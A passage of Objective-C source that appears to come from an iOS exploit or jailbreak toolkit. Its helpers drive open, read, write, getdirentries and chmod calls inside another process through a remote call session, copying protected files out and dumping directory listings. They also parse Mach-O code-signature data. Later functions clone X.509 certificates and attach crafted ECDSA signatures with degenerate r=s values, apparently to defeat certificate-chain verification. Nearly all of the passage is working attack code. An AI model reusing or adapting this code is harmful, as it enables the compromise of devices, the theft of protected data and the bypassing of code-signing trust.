    uint64_t dfdRaw = 0;
    if (!KPRPlantString(ctx->s, ctx->setjmpFn, pathB, dst.UTF8String, ioReport, "txm72.cp_dst")) {
        uint64_t c1[1] = { (uint64_t)(int64_t)sfd };
        uint64_t cr1 = 0;
        KPRSessionCall(ctx->s, ctx->closeFn, c1, 1, NULL, 0, 5000, &cr1, ioReport, "txm72.cp_cl1");
        return NO;
    }
    uint64_t oa2[3] = { pathB, (uint64_t)(O_WRONLY | O_CREAT | O_TRUNC), 0755 };
    KPRSessionCall(ctx->s, ctx->openFn, oa2, 3, NULL, 0, 6000, &dfdRaw, ioReport, "txm72.cp_open_dst");
    int32_t dfd = KPRRetInt32(dfdRaw);
    if (dfd < 0) {
        if (outErrno) *outErrno = KPXT_LdErrno(ctx, [dst stringByAppendingString:@".errno"], ioReport);
        uint64_t c1[1] = { (uint64_t)(int64_t)sfd };
        uint64_t cr1 = 0;
        KPRSessionCall(ctx->s, ctx->closeFn, c1, 1, NULL, 0, 5000, &cr1, ioReport, "txm72.cp_cl2");
        return NO;
    }

    size_t total = 0;
    BOOL ok = YES;
    uint64_t dataSlot = ctx->bufBase + 0x12000;
    int maxChunks = (int)((maxBytes + 0xffffULL) / 0x10000ULL) + 1;
    @try {
        for (int chunk = 0; chunk < maxChunks; chunk++) {
            if (total >= maxBytes) break;
            size_t want = 0x10000;
            if (maxBytes - total < want) want = maxBytes - total;
            if (expectedSize > 0) {
                if (total >= expectedSize) break;
                if (expectedSize - total < want) want = expectedSize - total;
            }
            uint64_t ra[3] = { (uint64_t)(int64_t)sfd, dataSlot, (uint64_t)want };
            uint64_t rr = 0;
            if (!KPRSessionCall(ctx->s, ctx->readFn, ra, 3, NULL, 0, 8000, &rr, ioReport, "txm72.cp_read")) {
                ok = NO; break;
            }
            int64_t nr = (int64_t)(int32_t)KPRRetInt32(rr);
            if (nr <= 0) break;
            size_t off = 0;
            while (off < (size_t)nr) {
                uint64_t wa[3] = { (uint64_t)(int64_t)dfd, dataSlot + off, (uint64_t)((size_t)nr - off) };
                uint64_t wr = 0;
                if (!KPRSessionCall(ctx->s, ctx->writeFn, wa, 3, NULL, 0, 8000, &wr, ioReport, "txm72.cp_write")) {
                    ok = NO; break;
                }
                int64_t wn = (int64_t)(int32_t)KPRRetInt32(wr);
                if (wn <= 0) { ok = NO; break; }
                off += (size_t)wn;
            }
            if (!ok) break;
            total += (size_t)nr;
            if (expectedSize > 0 && total >= expectedSize) break;
        }
    } @finally {
        uint64_t c1[1] = { (uint64_t)(int64_t)sfd };
        uint64_t c2[1] = { (uint64_t)(int64_t)dfd };
        uint64_t cr1 = 0, cr2 = 0;
        KPRSessionCall(ctx->s, ctx->closeFn, c1, 1, NULL, 0, 5000, &cr1, ioReport, "txm72.cp_cl_s");
        KPRSessionCall(ctx->s, ctx->closeFn, c2, 1, NULL, 0, 5000, &cr2, ioReport, "txm72.cp_cl_d");
        uint64_t ca[2] = { pathB, 0755 };
        KPRSessionCall(ctx->s, ctx->chmodFn, ca, 2, NULL, 0, 5000, &cr2, ioReport, "txm72.cp_chmod");
    }
    if (outCopied) *outCopied = total;
    return ok && total > 0 && (expectedSize == 0 || total == expectedSize);
}

static NSArray<NSString *> *KPXT_LdListDir(KPXTLd *ctx, NSString *dirPath, NSMutableDictionary<NSString *, NSNumber *> **outTypes,
                                           NSString **outNote, NSString *dumpLocalPath, NSMutableString *ioReport) {
    NSMutableString *notes = [NSMutableString string];
    NSMutableArray<NSString *> *names = [NSMutableArray array];
    NSMutableDictionary<NSString *, NSNumber *> *types = [NSMutableDictionary dictionary];

    NSError *lerr = nil;
    NSArray<NSString *> *local = [NSFileManager.defaultManager contentsOfDirectoryAtPath:dirPath error:&lerr];
    if (local.count) {
        [notes appendFormat:@"local=%lu ", (unsigned long)local.count];
        for (NSString *n in local) {
            if (!n.length || [types objectForKey:n]) continue;
            [names addObject:n];
            BOOL isDir = NO;
            [NSFileManager.defaultManager fileExistsAtPath:[dirPath stringByAppendingPathComponent:n] isDirectory:&isDir];
            types[n] = @(isDir ? 4 : 8);
        }
    } else {
        [notes appendFormat:@"localErr=%@ ", lerr ? [NSString stringWithFormat:@"%ld", (long)lerr.code] : @"empty"];
    }

    if (ctx && ctx->s && ctx->s->havePending) {
        uint64_t gdeFn = KPXT_LdFn(ctx, "getdirentries");
        uint64_t pathA = ctx->bufBase + 0x10000;
        uint64_t pathB = ctx->bufBase + 0x11000;
        [notes appendFormat:@"gdeFn=%d ", gdeFn != 0];
        if (gdeFn && KPRPlantString(ctx->s, ctx->setjmpFn, pathA, dirPath.UTF8String, ioReport, "txm72.dir_p")) {
            uint64_t oa[3] = { pathA, 0, 0 };
            uint64_t oraw = 0;
            KPRSessionCall(ctx->s, ctx->openFn, oa, 3, NULL, 0, 6000, &oraw, ioReport, "txm72.dir_open");
            int32_t fd = KPRRetInt32(oraw);
            if (fd < 0) {
                int e = KPXT_LdErrno(ctx, [dumpLocalPath stringByAppendingString:@".e"], ioReport);
                [notes appendFormat:@"ldOpenErr=%d ", e];
            } else {
                [[NSData data] writeToFile:dumpLocalPath atomically:NO];
                chmod(dumpLocalPath.fileSystemRepresentation, 0644);
                int32_t ofd = -1;
                if (KPRPlantString(ctx->s, ctx->setjmpFn, pathB, dumpLocalPath.UTF8String, ioReport, "txm72.dump_p")) {
                    uint64_t oa2[3] = { pathB, (uint64_t)(O_WRONLY | O_CREAT | O_TRUNC), 0644 };
                    uint64_t or2 = 0;
                    KPRSessionCall(ctx->s, ctx->openFn, oa2, 3, NULL, 0, 6000, &or2, ioReport, "txm72.dump_open");
                    ofd = KPRRetInt32(or2);
                }
                if (ofd >= 0) {
                    uint64_t dataSlot = ctx->bufBase + 0x30000;
                    uint64_t basepSlot = ctx->bufBase + 0x10800;
                    uint64_t zero64 = 0;
                    KPRPlantBytes(ctx->s, ctx->setjmpFn, basepSlot, &zero64, 8, ioReport, "txm72.basep0");
                    int chunks = 0;
                    size_t totalDump = 0;
                    for (int ci = 0; ci < 32; ci++) {
                        if (!ctx->s->havePending) break;
                        uint64_t ga[4] = { (uint64_t)(int64_t)fd, dataSlot, 0x10000, basepSlot };
                        uint64_t gr = 0;
                        if (!KPRSessionCall(ctx->s, gdeFn, ga, 4, NULL, 0, 6000, &gr, ioReport, "txm72.gde")) break;
                        int32_t n = KPRRetInt32(gr);
                        if (n <= 0) {
                            if (n < 0 && ci == 0) {
                                int e = KPXT_LdErrno(ctx, [dumpLocalPath stringByAppendingString:@".e2"], ioReport);
                                [notes appendFormat:@"gdeErr=%d ", e];
                            }
                            break;
                        }
                        uint64_t wa[3] = { (uint64_t)(int64_t)ofd, dataSlot, (uint64_t)n };
                        uint64_t wr = 0;
                        if (!KPRSessionCall(ctx->s, ctx->writeFn, wa, 3, NULL, 0, 6000, &wr, ioReport, "txm72.gde_wr")) break;
                        int32_t wn = KPRRetInt32(wr);
                        if (wn != n) break;
                        chunks++;
                        totalDump += (size_t)n;
                    }
                    [notes appendFormat:@"ldChunks=%d ldBytes=%zu ", chunks, totalDump];
                    uint64_t co[1] = { (uint64_t)(int64_t)ofd };
                    uint64_t cor = 0;
                    KPRSessionCall(ctx->s, ctx->closeFn, co, 1, NULL, 0, 5000, &cor, ioReport, "txm72.dump_close");
                } else {
                    [notes appendFormat:@"dumpOpenFail "];
                }
                uint64_t cfd[1] = { (uint64_t)(int64_t)fd };
                uint64_t cfr = 0;
                KPRSessionCall(ctx->s, ctx->closeFn, cfd, 1, NULL, 0, 5000, &cfr, ioReport, "txm72.dir_close");
            }
        }
        NSData *dd = [NSData dataWithContentsOfFile:dumpLocalPath];
        unlink(dumpLocalPath.fileSystemRepresentation);
        NSUInteger parsedLD = 0, badRec = 0;
        size_t useReclenOff = 4, useNameOff = 8;
        BOOL layoutOK = NO;
        if (dd.length >= 36) {
            const uint8_t *b = (const uint8_t *)dd.bytes;
            uint16_t r0 = 0, r1 = 0;
            memcpy(&r0, b + 4, 2);
            if (r0 >= 12 && r0 <= 1060 && (r0 % 4) == 0 && r0 + 24 <= dd.length) {
                memcpy(&r1, b + r0 + 4, 2);
                if (r1 >= 12 && r1 <= 1060 && (r1 % 4) == 0 && r0 + r1 <= dd.length &&
                    b[8] == '.' && b[9] == 0 && b[r0 + 8] == '.' && b[r0 + 9] == '.' && b[r0 + 10] == 0) {
                    layoutOK = YES;
                }
            }
            if (!layoutOK) {
                NSUInteger nameCands[] = { 8, 12, 16, 20, 21, 24 };
                NSUInteger reclCands[] = { 4, 8, 16, 12 };
                for (int ni = 0; ni < 6 && !layoutOK; ni++) {
                    size_t noff = nameCands[ni];
                    if (noff + 4 > dd.length || !(b[noff] == '.' && b[noff + 1] == 0)) continue;
                    for (int ri = 0; ri < 4 && !layoutOK; ri++) {
                        size_t roff = reclCands[ri];
                        if (roff + 2 > noff) continue;
                        uint16_t rr0 = 0;
                        memcpy(&rr0, b + roff, 2);
                        if (rr0 < 12 || rr0 > 1060 || (rr0 % 4) != 0 || rr0 + noff + 3 > dd.length) continue;
                        size_t o1 = rr0;
                        if (!(b[o1 + noff] == '.' && b[o1 + noff + 1] == '.' && b[o1 + noff + 2] == 0)) continue;
                        uint16_t rr1 = 0;
                        memcpy(&rr1, b + o1 + roff, 2);
                        if (rr1 < 12 || rr1 > 1060 || (rr1 % 4) != 0 || o1 + rr1 > dd.length) continue;
                        useReclenOff = roff;
                        useNameOff = noff;
                        layoutOK = YES;
                    }
                }
            }
        }
        if (layoutOK) {
            size_t off = 0;
            while (off + useNameOff + 2 <= dd.length) {
                const uint8_t *p = (const uint8_t *)dd.bytes + off;
                uint16_t reclen = 0;
                memcpy(&reclen, p + useReclenOff, 2);
                if (reclen < 12 || reclen < useNameOff + 2 || reclen > 1100 || (reclen % 4) != 0 || off + reclen > dd.length) {
                    badRec++;
                    break;
                }
                size_t maxN = (size_t)(reclen - useNameOff);
                size_t useN = 0;
                while (useN < maxN && p[useNameOff + useN] != 0) useN++;
                if (useN > 1024) useN = 1024;
                NSString *nm = [[NSString alloc] initWithBytes:p + useNameOff length:useN encoding:NSUTF8StringEncoding];
                if (nm.length && ![nm isEqualToString:@"."] && ![nm isEqualToString:@".."]) {
                    parsedLD++;
                    if (![types objectForKey:nm]) {
                        [names addObject:nm];
                        uint8_t dtype = (useNameOff == 8) ? p[6] : ((useNameOff >= 2) ? p[useNameOff - 2] : 0);
                        types[nm] = @(dtype);
                    }
                }
                off += reclen;
            }
        }
        NSMutableString *hx = [NSMutableString string];
        NSUInteger hxN = MIN(dd.length, (NSUInteger)32);
        for (NSUInteger hi = 0; hi < hxN; hi++) [hx appendFormat:@"%02x", ((const uint8_t *)dd.bytes)[hi]];
        [notes appendFormat:@"ldLayout=%d rOff=%zu nOff=%zu ldDirent=%lu bad=%lu h32=%@",
         layoutOK, useReclenOff, useNameOff, (unsigned long)parsedLD, (unsigned long)badRec, hx];
    }
    if (outTypes) *outTypes = types;
    if (outNote) *outNote = notes;
    return names;
}






static BOOL KPXT_LdStreamFdRange(KPXTLd *ctx, int32_t sfd, int32_t dfd, uint64_t startOff, uint64_t wantLen,
                                 size_t *outWrote, NSMutableString *ioReport, const char *tagLabel) {
    size_t total = 0;
    if (wantLen == 0) { if (outWrote) *outWrote = 0; return YES; }
    uint64_t lseekFn = KPXT_LdFn(ctx, "lseek");
    if (!lseekFn) return NO;
    uint64_t la[3] = { (uint64_t)(int64_t)sfd, startOff, 0 };
    uint64_t lr = 0;
    if (!KPRSessionCall(ctx->s, lseekFn, la, 3, NULL, 0, 5000, &lr, ioReport, tagLabel)) return NO;
    if ((int64_t)lr < 0) return NO;

    uint64_t dataSlot = ctx->bufBase + 0x20000;
    BOOL ok = YES;
    while (total < wantLen && ctx->s->havePending) {
        uint64_t chunk = wantLen - total;
        if (chunk > 0x20000ULL) chunk = 0x20000ULL;
        uint64_t ra[3] = { (uint64_t)(int64_t)sfd, dataSlot, chunk };
        uint64_t rr = 0;
        if (!KPRSessionCall(ctx->s, ctx->readFn, ra, 3, NULL, 0, 8000, &rr, ioReport, "txm74.rd")) { ok = NO; break; }
        int64_t nr = (int64_t)(int32_t)KPRRetInt32(rr);
        if (nr <= 0) break;
        size_t off = 0;
        while (off < (size_t)nr) {
            uint64_t wa[3] = { (uint64_t)(int64_t)dfd, dataSlot + off, (uint64_t)((size_t)nr - off) };
            uint64_t wr = 0;
            if (!KPRSessionCall(ctx->s, ctx->writeFn, wa, 3, NULL, 0, 8000, &wr, ioReport, "txm74.wr")) { ok = NO; break; }
            int64_t wn = (int64_t)(int32_t)KPRRetInt32(wr);
            if (wn <= 0) { ok = NO; break; }
            off += (size_t)wn;
        }
        if (!ok) break;
        total += (size_t)nr;
    }
    if (outWrote) *outWrote = total;
    return ok && total > 0;
}

static BOOL KPXT_LdReadSliceToFile(KPXTLd *ctx, NSString *src, uint64_t off, uint64_t len, NSString *dst,
                                   size_t *outBytes, int *outErr, NSMutableString *ioReport) {
    if (outBytes) *outBytes = 0;
    if (outErr) *outErr = 0;
    uint64_t pathA = ctx->bufBase + 0x10000;
    uint64_t pathB = ctx->bufBase + 0x11000;
    if (!KPRPlantString(ctx->s, ctx->setjmpFn, pathA, src.UTF8String, ioReport, "txm74.rs_p1")) return NO;
    uint64_t oa1[3] = { pathA, 0, 0 };
    uint64_t or1 = 0;
    if (!KPRSessionCall(ctx->s, ctx->openFn, oa1, 3, NULL, 0, 6000, &or1, ioReport, "txm74.rs_o1")) return NO;
    int32_t sfd = KPRRetInt32(or1);
    if (sfd < 0) {
        if (outErr) *outErr = KPXT_LdErrno(ctx, [dst stringByAppendingString:@".e"], ioReport);
        return NO;
    }
    if (!KPRPlantString(ctx->s, ctx->setjmpFn, pathB, dst.UTF8String, ioReport, "txm74.rs_p2")) {
        uint64_t c1[1] = { (uint64_t)(int64_t)sfd };
        uint64_t cr1 = 0;
        KPRSessionCall(ctx->s, ctx->closeFn, c1, 1, NULL, 0, 5000, &cr1, ioReport, "txm74.rs_c1");
        return NO;
    }
    uint64_t oa2[3] = { pathB, (uint64_t)(O_WRONLY | O_CREAT | O_TRUNC), 0644 };
    uint64_t or2 = 0;
    KPRSessionCall(ctx->s, ctx->openFn, oa2, 3, NULL, 0, 6000, &or2, ioReport, "txm74.rs_o2");
    int32_t dfd = KPRRetInt32(or2);
    if (dfd < 0) {
        uint64_t c1[1] = { (uint64_t)(int64_t)sfd };
        uint64_t cr1 = 0;
        KPRSessionCall(ctx->s, ctx->closeFn, c1, 1, NULL, 0, 5000, &cr1, ioReport, "txm74.rs_c2");
        return NO;
    }
    size_t wrote = 0;
    BOOL ok = NO;
    @try {
        ok = KPXT_LdStreamFdRange(ctx, sfd, dfd, off, len, &wrote, ioReport, "txm74.rs_lseek");
    } @finally {
        uint64_t c1[1] = { (uint64_t)(int64_t)sfd };
        uint64_t c2[1] = { (uint64_t)(int64_t)dfd };
        uint64_t cr1 = 0, cr2 = 0;
        KPRSessionCall(ctx->s, ctx->closeFn, c1, 1, NULL, 0, 5000, &cr1, ioReport, "txm74.rs_cl1");
        KPRSessionCall(ctx->s, ctx->closeFn, c2, 1, NULL, 0, 5000, &cr2, ioReport, "txm74.rs_cl2");
    }
    if (outBytes) *outBytes = wrote;
    return ok;
}

static BOOL KPXT_LdCopyHeadTail(KPXTLd *ctx, NSString *src, NSString *dst, uint64_t headBytes, uint64_t tailBytes,
                                size_t *outCopied, int64_t *outFSize, NSMutableString *ioReport) {
    if (outCopied) *outCopied = 0;
    if (outFSize) *outFSize = 0;
    uint64_t pathA = ctx->bufBase + 0x10000;
    uint64_t pathB = ctx->bufBase + 0x11000;
    uint64_t lseekFn = KPXT_LdFn(ctx, "lseek");
    if (!lseekFn) return NO;
    if (!KPRPlantString(ctx->s, ctx->setjmpFn, pathA, src.UTF8String, ioReport, "txm74.ht_p1")) return NO;
    uint64_t oa1[3] = { pathA, 0, 0 };
    uint64_t or1 = 0;
    if (!KPRSessionCall(ctx->s, ctx->openFn, oa1, 3, NULL, 0, 6000, &or1, ioReport, "txm74.ht_o1")) return NO;
    int32_t sfd = KPRRetInt32(or1);
    if (sfd < 0) return NO;

    uint64_t ea[3] = { (uint64_t)(int64_t)sfd, 0, 2 };
    uint64_t er = 0;
    int64_t fsize = 0;
    if (KPRSessionCall(ctx->s, lseekFn, ea, 3, NULL, 0, 5000, &er, ioReport, "txm74.ht_lend") && (int64_t)er > 0) {
        fsize = (int64_t)er;
    }
    if (outFSize) *outFSize = fsize;

    if (!KPRPlantString(ctx->s, ctx->setjmpFn, pathB, dst.UTF8String, ioReport, "txm74.ht_p2")) {
        uint64_t c1[1] = { (uint64_t)(int64_t)sfd };
        uint64_t cr1 = 0;
        KPRSessionCall(ctx->s, ctx->closeFn, c1, 1, NULL, 0, 5000, &cr1, ioReport, "txm74.ht_c0");
        return NO;
    }
    [[NSData data] writeToFile:dst atomically:NO];
    chmod(dst.fileSystemRepresentation, 0644);
    uint64_t oa2[3] = { pathB, (uint64_t)(O_WRONLY | O_CREAT | O_TRUNC), 0644 };
    uint64_t or2 = 0;
    KPRSessionCall(ctx->s, ctx->openFn, oa2, 3, NULL, 0, 6000, &or2, ioReport, "txm74.ht_o2");
    int32_t dfd = KPRRetInt32(or2);
    if (dfd < 0) {
        uint64_t c1[1] = { (uint64_t)(int64_t)sfd };
        uint64_t cr1 = 0;
        KPRSessionCall(ctx->s, ctx->closeFn, c1, 1, NULL, 0, 5000, &cr1, ioReport, "txm74.ht_c1");
        return NO;
    }
    size_t w1 = 0, w2 = 0;
    BOOL ok1 = NO, ok2 = YES;
    @try {
        uint64_t p1len = headBytes;
        if (fsize > 0 && (uint64_t)fsize < p1len) p1len = (uint64_t)fsize;
        ok1 = KPXT_LdStreamFdRange(ctx, sfd, dfd, 0, p1len, &w1, ioReport, "txm74.ht_ls1");
        uint64_t start2 = 0, len2 = 0;
        if (fsize > 0) {
            uint64_t fu = (uint64_t)fsize;
            uint64_t end2 = fu;
            start2 = fu > tailBytes ? (fu - tailBytes) : 0;
            uint64_t endP1 = p1len < fu ? p1len : fu;
            if (start2 < endP1) start2 = endP1;
            len2 = end2 > start2 ? (end2 - start2) : 0;
        }
        if (len2 > 0) {
            ok2 = KPXT_LdStreamFdRange(ctx, sfd, dfd, start2, len2, &w2, ioReport, "txm74.ht_ls2");
        }
    } @finally {
        uint64_t c1[1] = { (uint64_t)(int64_t)sfd };
        uint64_t c2[1] = { (uint64_t)(int64_t)dfd };
        uint64_t cr1 = 0, cr2 = 0;
        KPRSessionCall(ctx->s, ctx->closeFn, c1, 1, NULL, 0, 5000, &cr1, ioReport, "txm74.ht_cl1");
        KPRSessionCall(ctx->s, ctx->closeFn, c2, 1, NULL, 0, 5000, &cr2, ioReport, "txm74.ht_cl2");
    }
    if (outCopied) *outCopied = w1 + w2;
    return ok1 && ok2 && (w1 + w2) > 0;
}

static BOOL KPXT_LdHdrCSInfo(NSData *hdr, uint32_t *outCsOff, uint32_t *outCsSz, BOOL *outAne) {
    if (outCsOff) *outCsOff = 0;
    if (outCsSz) *outCsSz = 0;
    if (outAne) *outAne = NO;
    if (!hdr || hdr.length < 32) return NO;
    const uint8_t *b = (const uint8_t *)hdr.bytes;
    size_t n = hdr.length;
    uint32_t mg = 0, ncmds = 0;
    memcpy(&mg, b, 4);
    memcpy(&ncmds, b + 16, 4);
    if (mg != 0xfeedfacf || ncmds == 0 || ncmds > 1024) return NO;
    uint64_t cmdOff = 32;
    BOOL foundLC = NO, ane = NO;
    for (uint32_t i = 0; i < ncmds && cmdOff + 8 <= n; i++) {
        uint32_t cmd = 0, csz = 0;
        memcpy(&cmd, b + cmdOff, 4);
        memcpy(&csz, b + cmdOff + 4, 4);
        if (csz < 8 || cmdOff + csz > n) break;
        if (cmd == 0x1d && csz >= 16) {
            uint32_t doff = 0, dsz = 0;
            memcpy(&doff, b + cmdOff + 8, 4);
            memcpy(&dsz, b + cmdOff + 12, 4);
            if (outCsOff) *outCsOff = doff;
            if (outCsSz) *outCsSz = dsz;
            foundLC = (doff > 0 && dsz >= 16);
        } else if (cmd == 0xc || cmd == 0xd || cmd == 0x80000018 || cmd == 0x8000001c || cmd == 0x80000020) {
            uint32_t noff = 0;
            memcpy(&noff, b + cmdOff + 8, 4);
            if (noff >= 8 && noff < csz) {
                size_t maxl = (size_t)(csz - noff);
                size_t l = 0;
                const uint8_t *np = b + cmdOff + noff;
                while (l < maxl && np[l] != 0) l++;
                NSString *dn = [[NSString alloc] initWithBytes:np length:l encoding:NSUTF8StringEncoding];
                NSString *dl = dn.lowercaseString;
                if ([dl containsString:@"neural"] || [dl containsString:@"coreml"]) ane = YES;
            }
        }
        cmdOff += csz;
    }
    if (outAne) *outAne = ane;
    return foundLC;
}

#pragma mark v4 X.509 cert field extraction, clone & chain-edge pair finder

static NSDictionary *KPXT4ExtractCertDict(NSData *cert) {
    const uint8_t *b = (const uint8_t *)cert.bytes;
    size_t total = cert.length;
    KPDerSpan cRoot;
    if (!KPDerReadSpan(b, total, 0, &cRoot) || cRoot.tag != 0x30 || cRoot.tlvLen != total) return nil;
    NSMutableArray<NSValue *> *cCh = [NSMutableArray array];
    if (!KPCollectChildSpans(b, total, cRoot.contentOff, cRoot.contentLen, cCh) || cCh.count < 3) return nil;
    KPDerSpan tbsSp, saSp, svSp;
    if (!KPDerReadSpan(b, total, [cCh[0] rangeValue].location, &tbsSp) || tbsSp.tag != 0x30) return nil;
    if (!KPDerReadSpan(b, total, [cCh[1] rangeValue].location, &saSp) || saSp.tag != 0x30) return nil;
    if (!KPDerReadSpan(b, total, [cCh[2] rangeValue].location, &svSp) || svSp.tag != 0x03 || svSp.contentLen < 2) return nil;

    NSMutableArray<NSValue *> *tCh = [NSMutableArray array];
    if (!KPCollectChildSpans(b, total, tbsSp.contentOff, tbsSp.contentLen, tCh) || tCh.count == 0) return nil;
    KPDerSpan sp0;
    if (!KPDerReadSpan(b, total, [tCh[0] rangeValue].location, &sp0)) return nil;
    NSUInteger idxSerial = (sp0.tag == 0xa0) ? 1 : 0;
    if (idxSerial + 5 >= tCh.count) return nil;
    KPDerSpan serSp, tsaSp, issSp, subSp, spkiSp;
    if (!KPDerReadSpan(b, total, [tCh[idxSerial] rangeValue].location, &serSp) || serSp.tag != 0x02) return nil;
    if (!KPDerReadSpan(b, total, [tCh[idxSerial + 1] rangeValue].location, &tsaSp) || tsaSp.tag != 0x30) return nil;
    if (!KPDerReadSpan(b, total, [tCh[idxSerial + 2] rangeValue].location, &issSp) || issSp.tag != 0x30) return nil;
    if (!KPDerReadSpan(b, total, [tCh[idxSerial + 4] rangeValue].location, &subSp) || subSp.tag != 0x30) return nil;
    if (!KPDerReadSpan(b, total, [tCh[idxSerial + 5] rangeValue].location, &spkiSp) || spkiSp.tag != 0x30) return nil;

    NSMutableArray<NSValue *> *saCh = [NSMutableArray array];
    if (!KPCollectChildSpans(b, total, saSp.contentOff, saSp.contentLen, saCh) || saCh.count < 1) return nil;
    KPDerSpan saOid;
    if (!KPDerReadSpan(b, total, [saCh[0] rangeValue].location, &saOid) || saOid.tag != 0x06) return nil;
    NSData *saOIDData = [NSData dataWithBytes:b + saOid.contentOff length:saOid.contentLen];

    NSMutableArray<NSValue *> *spkiCh = [NSMutableArray array];
    NSData *curveOIDData = [NSData data];
    size_t pubKeyBitStrContentLen = 0;
    if (KPCollectChildSpans(b, total, spkiSp.contentOff, spkiSp.contentLen, spkiCh) && spkiCh.count >= 2) {
        KPDerSpan algSp, bitSp;
        if (KPDerReadSpan(b, total, [spkiCh[0] rangeValue].location, &algSp) &&
            KPDerReadSpan(b, total, [spkiCh[1] rangeValue].location, &bitSp)) {
            pubKeyBitStrContentLen = bitSp.contentLen;
            if (algSp.tag == 0x30) {
                NSMutableArray<NSValue *> *algCh = [NSMutableArray array];
                if (KPCollectChildSpans(b, total, algSp.contentOff, algSp.contentLen, algCh) && algCh.count >= 2) {
                    KPDerSpan cOidSp;
                    if (KPDerReadSpan(b, total, [algCh[1] rangeValue].location, &cOidSp) && cOidSp.tag == 0x06) {
                        curveOIDData = [NSData dataWithBytes:b + cOidSp.contentOff length:cOidSp.contentLen];
                    }
                }
            }
        }
    }

    static const uint8_t kEcSha1[]   = { 0x2a, 0x86, 0x48, 0xce, 0x3d, 0x04, 0x01 };
    static const uint8_t kEcSha224[] = { 0x2a, 0x86, 0x48, 0xce, 0x3d, 0x04, 0x03, 0x01 };
    static const uint8_t kEcSha256[] = { 0x2a, 0x86, 0x48, 0xce, 0x3d, 0x04, 0x03, 0x02 };
    static const uint8_t kEcSha384[] = { 0x2a, 0x86, 0x48, 0xce, 0x3d, 0x04, 0x03, 0x03 };
    static const uint8_t kEcSha512[] = { 0x2a, 0x86, 0x48, 0xce, 0x3d, 0x04, 0x03, 0x04 };
    int hk = 0;
    if (saOIDData.length == sizeof(kEcSha1) && memcmp(saOIDData.bytes, kEcSha1, sizeof(kEcSha1)) == 0) hk = 1;
    else if (saOIDData.length == sizeof(kEcSha224) && memcmp(saOIDData.bytes, kEcSha224, sizeof(kEcSha224)) == 0) hk = 2;
    else if (saOIDData.length == sizeof(kEcSha256) && memcmp(saOIDData.bytes, kEcSha256, sizeof(kEcSha256)) == 0) hk = 3;
    else if (saOIDData.length == sizeof(kEcSha384) && memcmp(saOIDData.bytes, kEcSha384, sizeof(kEcSha384)) == 0) hk = 4;
    else if (saOIDData.length == sizeof(kEcSha512) && memcmp(saOIDData.bytes, kEcSha512, sizeof(kEcSha512)) == 0) hk = 5;

    static const uint8_t kP256Curve[] = { 0x2a, 0x86, 0x48, 0xce, 0x3d, 0x03, 0x01, 0x07 };
    static const uint8_t kP384Curve[] = { 0x2b, 0x81, 0x04, 0x00, 0x22 };
    static const uint8_t kP521Curve[] = { 0x2b, 0x81, 0x04, 0x00, 0x23 };
    int ck = 0;
    if (curveOIDData.length == sizeof(kP256Curve) && memcmp(curveOIDData.bytes, kP256Curve, sizeof(kP256Curve)) == 0) ck = 1;
    else if (curveOIDData.length == sizeof(kP384Curve) && memcmp(curveOIDData.bytes, kP384Curve, sizeof(kP384Curve)) == 0) ck = 2;
    else if (curveOIDData.length == sizeof(kP521Curve) && memcmp(curveOIDData.bytes, kP521Curve, sizeof(kP521Curve)) == 0) ck = 3;
    else {
        size_t ptLen = pubKeyBitStrContentLen > 0 ? pubKeyBitStrContentLen - 1 : 0;
        if (ptLen == 65) ck = 1;
        else if (ptLen == 97) ck = 2;
        else if (ptLen == 133) ck = 3;
    }

    return @{
        @"tbs": [NSData dataWithBytes:b + tbsSp.tlvOff length:tbsSp.tlvLen],
        @"sigAlg": [NSData dataWithBytes:b + saSp.tlvOff length:saSp.tlvLen],
        @"issuer": [NSData dataWithBytes:b + issSp.tlvOff length:issSp.tlvLen],
        @"serial": [NSData dataWithBytes:b + serSp.tlvOff length:serSp.tlvLen],
        @"subject": [NSData dataWithBytes:b + subSp.tlvOff length:subSp.tlvLen],
        @"sigAlgOID": saOIDData ?: [NSData data],
        @"curveOID": curveOIDData ?: [NSData data],
        @"hk": @(hk),
        @"ck": @(ck),
    };
}

static BOOL KPXT4ComputeDigestForHashKind(int hashKind, NSData *data, uint8_t *digestOut, size_t *dlenOut) {
    const uint8_t *p = (const uint8_t *)data.bytes;
    CC_LONG n = (CC_LONG)data.length;
    if (hashKind == 1) { CC_SHA1(p, n, digestOut); *dlenOut = 20; return YES; }
    if (hashKind == 2) { CC_SHA224(p, n, digestOut); *dlenOut = 28; return YES; }
    if (hashKind == 3) { CC_SHA256(p, n, digestOut); *dlenOut = 32; return YES; }
    if (hashKind == 4) { CC_SHA384(p, n, digestOut); *dlenOut = 48; return YES; }
    if (hashKind == 5) { CC_SHA512(p, n, digestOut); *dlenOut = 64; return YES; }
    return NO;
}

static NSData *KPXT4CloneCertWithWindowSig(NSDictionary *ci, int issuerCurveKind, BOOL isTrig) {
    const uint8_t *q = NULL;
    size_t qlen = 0;
    if (issuerCurveKind == 1) { q = kXT4Q256; qlen = sizeof(kXT4Q256); }
    else if (issuerCurveKind == 2) { q = kXT4Q384; qlen = sizeof(kXT4Q384); }
    else if (issuerCurveKind == 3) { q = kXT4Q521; qlen = sizeof(kXT4Q521); }
    else return nil;
    int hk = [ci[@"hk"] intValue];
    if (!hk) return nil;

    NSData *intR = nil;
    if (isTrig) {
        uint8_t digest[64];
        size_t dlen = 0;
        if (!KPXT4ComputeDigestForHashKind(hk, ci[@"tbs"], digest, &dlen)) return nil;
        uint8_t zmod[66];
        memset(zmod, 0, sizeof(zmod));
        size_t takeLen = MIN(dlen, qlen);
        KPXT4DigestModQ(digest, takeLen, q, qlen, zmod);
        intR = KPXT4DerMakeBigInt(zmod, qlen);
    } else {
        uint8_t oneB = 1;
        intR = KPXT4DerMakeBigInt(&oneB, 1);
    }
    if (!intR) return nil;
    NSMutableData *rsBody = [NSMutableData dataWithData:intR];
    [rsBody appendData:intR];
    NSData *sigSeq = KPDerMakeTLV(0x30, (const uint8_t *)rsBody.bytes, rsBody.length);

    NSMutableData *bitContent = [NSMutableData dataWithLength:sigSeq.length + 1];
    uint8_t *bc = (uint8_t *)bitContent.mutableBytes;
    bc[0] = 0; // 0 unused bits
    memcpy(bc + 1, sigSeq.bytes, sigSeq.length);
    NSData *newSigVal = KPDerMakeTLV(0x03, (const uint8_t *)bitContent.bytes, bitContent.length);

    NSMutableData *certBody = [NSMutableData dataWithData:ci[@"tbs"]];
    [certBody appendData:ci[@"sigAlg"]];
    [certBody appendData:newSigVal];
    return KPDerMakeTLV(0x30, (const uint8_t *)certBody.bytes, certBody.length);
}

// Finds signer cert index via SignerInfo.sid (IssuerAndSerialNumber) and extracts SignerInfo digest OID hex
